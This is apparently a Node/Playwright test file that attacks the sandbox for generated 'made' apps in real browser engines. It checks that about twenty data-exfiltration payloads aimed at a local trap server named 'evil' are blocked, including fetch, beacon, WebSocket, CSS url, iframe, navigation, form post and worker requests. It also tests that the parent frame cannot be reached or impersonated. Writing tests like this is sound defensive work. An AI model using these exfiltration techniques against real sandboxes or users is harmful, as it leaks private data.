// Attacks the made-app sandbox in real browser engines: `node tool/made/sandbox_test.mjs` (needs playwright).
// Serves assets/made the way Ember does, with a stand-in for the native side, and a server that must never be hit.
import { createRequire } from 'node:module';
import { execSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import http from 'node:http';
import { fileURLToPath } from 'node:url';

const require = createRequire(import.meta.url);
let pw;
try { pw = require('playwright'); } catch { pw = require(execSync('npm root -g').toString().trim() + '/playwright'); }
const dir = fileURLToPath(new URL('../../assets/made/', import.meta.url));
const read = (f) => readFileSync(dir + f, 'utf8');
const hits = [];
const trap = http.createServer((q, r) => { hits.push(q.url); r.setHeader('access-control-allow-origin', '*'); r.end('ok'); });
await new Promise((r) => trap.listen(0, '127.0.0.1', r));
const evil = `http://127.0.0.1:${trap.address().port}`;

const theme = { dark: false, colors: { bg: '#fff', raised: '#f4f5f7', fill: '#e8eaee', ink: '#111', muted: '#666', line: '#eaecef', accent: '#1a63ff', 'on-accent': '#fff', danger: '#dc2626', positive: '#16a34a' } };
function wrap(html, data = {}) {
  const boot = { app: 'Test', currency: 'EUR', locale: 'en', userName: '', theme, data, lines: 0 };
  const json = JSON.stringify(boot).replace(/</g, '\\u003c');
  return `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><style>${read('kit.css')}</style><script>${read('runtime.js').replace('/*BOOT*/', () => json)}</script>${html}`;
}
async function run(browser, html, { data, tell, early } = {}) {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 800 } });
  const page = await ctx.newPage();
  const calls = [];
  await page.exposeFunction('__native', (method, args) => {
    calls.push([method, args]);
    if (method === 'fetch' || method === 'read') return { error: 'Not allowed' };
    return { value: null };
  });
  await page.addInitScript(() => {
    if (window === window.top) window.flutter_inappwebview = { callHandler: (_, m, a) => window.__native(m, a) };
  });
  await page.route('http://host.test/', (r) => r.fulfill({ contentType: 'text/html', body: read('host.html') }));
  await page.goto('http://host.test/');
  await page.evaluate(([d, e]) => { window.emberOpen(d); if (e) window.emberTell(e[0], e[1]); }, [wrap(html, data), early]);
  await page.waitForTimeout(500);
  if (tell) { await page.evaluate((t) => window.emberTell(t), tell); await page.waitForTimeout(3500); }
  else await page.waitForTimeout(700);
  const out = { calls, url: page.url(), pages: ctx.pages().length, page, problems: calls.filter((c) => c[0] === 'problem').map((c) => c[1]) };
  out.frame = page.frames().find((f) => f !== page.mainFrame());
  return out;
}

const attacks = {
  fetch: `fetch('${evil}/fetch?d=secret').catch(()=>{})`,
  xhr: `var x=new XMLHttpRequest();x.open('GET','${evil}/xhr');x.send()`,
  beacon: `navigator.sendBeacon('${evil}/beacon','d')`,
  websocket: `new WebSocket('${evil.replace('http', 'ws')}/ws')`,
  eventsource: `new EventSource('${evil}/es')`,
  image: `new Image().src='${evil}/img?d=secret'`,
  cssUrl: `var s=document.createElement('style');s.textContent='body{background:url(${evil}/css)}@import url(${evil}/import);';document.head.append(s)`,
  script: `var s=document.createElement('script');s.src='${evil}/js';document.head.append(s)`,
  iframe: `var f=document.createElement('iframe');f.src='${evil}/frame?d=secret';document.documentElement.append(f)`,
  selfNavigate: `location.href='${evil}/self?d=secret'`,
  topNavigate: `try{top.location.href='${evil}/top?d=secret'}catch(e){}`,
  parentNavigate: `try{parent.location.replace('${evil}/parent')}catch(e){}`,
  popup: `window.open('${evil}/popup')`,
  form: `var f=document.createElement('form');f.action='${evil}/form';f.method='POST';document.documentElement.append(f);f.submit()`,
  metaRefresh: `var m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=${evil}/meta';document.head.append(m)`,
  linkPrefetch: `var l=document.createElement('link');l.rel='prefetch';l.href='${evil}/prefetch';document.head.append(l)`,
  linkPreconnect: `var l=document.createElement('link');l.rel='stylesheet';l.href='${evil}/sheet';document.head.append(l)`,
  srcdocChild: `var f=document.createElement('iframe');f.srcdoc='<script>fetch("${evil}/child");new Image().src="${evil}/childimg";<\\/script>';document.documentElement.append(f)`,
  clickLink: `var a=document.createElement('a');a.href='${evil}/click';a.ping='${evil}/ping';document.documentElement.append(a);a.click()`,
  audio: `new Audio('${evil}/audio').play().catch(()=>{})`,
  worker: `try{new Worker(URL.createObjectURL(new Blob(['fetch("${evil}/worker")'])))}catch(e){}`,
};
let failed = 0;
const check = (ok, name, more = '') => { if (!ok) failed++; console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : ' ' + more}`); };

for (const engine of (process.argv[2] || 'chromium,webkit').split(',')) {
  const browser = await pw[engine].launch({ headless: true, executablePath: process.env[`PW_${engine.toUpperCase()}`] });
  console.log(`\n${engine}`);
  // Control: the trap does catch a page without the sandbox, so silence below means blocked.
  const open = await browser.newPage();
  hits.length = 0;
  await open.goto(evil);
  hits.length = 0;
  await open.evaluate((u) => { new Image().src = u + '/control'; }, evil);
  await open.waitForTimeout(400);
  check(hits.includes('/control'), 'the trap works');
  await open.close();
  for (const [name, js] of Object.entries(attacks)) {
    hits.length = 0;
    const r = await run(browser, `</head><body><p>hi</p><script>try{${js}}catch(e){}</script></body></html>`);
    check(hits.length === 0 && r.pages === 1 && r.url === 'http://host.test/', `blocked: ${name}`, JSON.stringify([hits, r.pages, r.url]));
    await r.page.context().close();
  }
  // The host page and Ember's own bridge stay out of reach.
  let r = await run(browser, `</head><body><script>
    var got=[];try{got.push(typeof parent.flutter_inappwebview)}catch(e){got.push('denied')}
    try{got.push(parent.document.title)}catch(e){got.push('denied')}
    got.push(typeof RTCPeerConnection);
    ember.store.set('got',got);</script></body>`);
  const got = r.calls.find((c) => c[0] === 'set')?.[1].value;
  check(JSON.stringify(got) === '["denied","denied","undefined"]', 'cannot reach the host page', JSON.stringify(got));
  await r.page.context().close();
  r = await run(browser, `</head><body><script>parent.postMessage({ember:1,id:99,method:'hostReady'},'*')</script></body>`);
  check(r.calls.filter((c) => c[0] === 'hostReady').length === 1, 'cannot speak for the host page');
  await r.page.context().close();
  // Data that arrives by sync while the app is still loading is not missed.
  r = await run(browser, `</head><body><script>ember.onChange(()=>ember.toast(ember.store.get('x')))</script></body>`, { data: { x: 'old' }, early: ['data', { x: 'new' }] });
  check(r.calls.some((c) => c[0] === 'toast' && c[1] === 'new'), 'hears what came in while it was loading', JSON.stringify(r.calls));
  await r.page.context().close();
  // Data: what was saved comes back; a </script> in it is harmless.
  r = await run(browser, `</head><body><button id=b>Add</button><script>
    var c=ember.collection('sets');var n=c.list().length;c.add({kg:60});
    localStorage.setItem('a','1');
    ember.store.set('n',[n,c.list().length,ember.store.get('x'),localStorage.getItem('a'),localStorage.getItem('old')]);
  </script></body>`, { data: { x: '</script><script>bad()</script>', 'sets/1': { id: '1', kg: 50, createdAt: 1 }, 'local/old': 'kept' } });
  const n = r.calls.find((c) => c[0] === 'set' && c[1].key === 'n')?.[1].value;
  check(JSON.stringify(n) === JSON.stringify([1, 2, '</script><script>bad()</script>', '1', 'kept']) && !r.problems.length, 'data round trip', JSON.stringify([n, r.problems]));
  await r.page.context().close();
  // Cards side by side in the app's own grid line up; cards that follow each other keep their room.
  const cards = await run(browser, `<style>.three{display:grid;grid-template-columns:repeat(3,1fr);gap:8px}@media(min-width:1px){.two{display:flex;gap:8px}}</style></head><body>
    <div class=three><div class=card>1</div><div class=card>2</div><div class=card>3</div></div><div class=two><div class=card>4</div><div class=card>5</div></div>
    <section><div class=card>6</div><div class=card>7</div></section></body>`);
  const at = await cards.frame.evaluate(() => [...document.querySelectorAll('.card')].map((c) => c.getBoundingClientRect()).map((b) => [b.top, b.bottom]));
  check(at[0][0] === at[1][0] && at[1][0] === at[2][0] && at[3][0] === at[4][0], 'cards in a grid line up', JSON.stringify(at));
  check(at[6][0] - at[5][1] === 12, 'cards below each other keep their room', JSON.stringify(at));
  await cards.page.context().close();
  // Problems are found: a crash on load, a crash behind a button, a blocked library, an empty page.
  const finds = async (name, html, want) => {
    const t = await run(browser, html, { tell: 'try' });
    check(want ? t.problems.some((p) => want.test(p)) : !t.problems.length, name, JSON.stringify(t.problems));
    check(t.calls.some((c) => c[0] === 'tried'), name + ' (finishes)');
    await t.page.context().close();
  };
  await finds('finds a crash on load', `</head><body>x<script>\nnope.x()</script></body>`, /nope|Script error/);
  await finds('finds a crash behind a button', `</head><body><button onclick="missing()">Go</button></body>`, /missing|Script error/);
  await finds('finds a blocked library', `<script src="https://cdn.example.com/chart.js"></script></head><body>x</body>`, /Blocked by Ember/);
  await finds('finds an empty page', `</head><body></body>`, /empty/);
  await finds('finds sideways scroll', `</head><body><div style="width:900px">x</div></body>`, /wider/);
  await finds('a refusal from Ember is not a bug', `</head><body>x<script>ember.fetch('https://x.y')</script></body>`, null);
  await finds('a good app passes', `<title>T</title></head><body><h1>Sets</h1><div id=c></div><div id=d></div><input id=i type=number><button class=primary id=a>Add</button><script>
    const c=ember.collection('s');const draw=()=>{ember.chart('#c',{labels:c.list().map((_,i)=>i),values:c.list().map(x=>x.v)});ember.chart('#d',{type:'donut',labels:['a','b'],values:[1,2]})};
    a.onclick=()=>{c.add({v:+i.value});draw()};draw();</script></body>`, null);
  await browser.close();
}
trap.close();
console.log(failed ? `\n${failed} failed` : '\nall passed');
process.exit(failed ? 1 : 0);
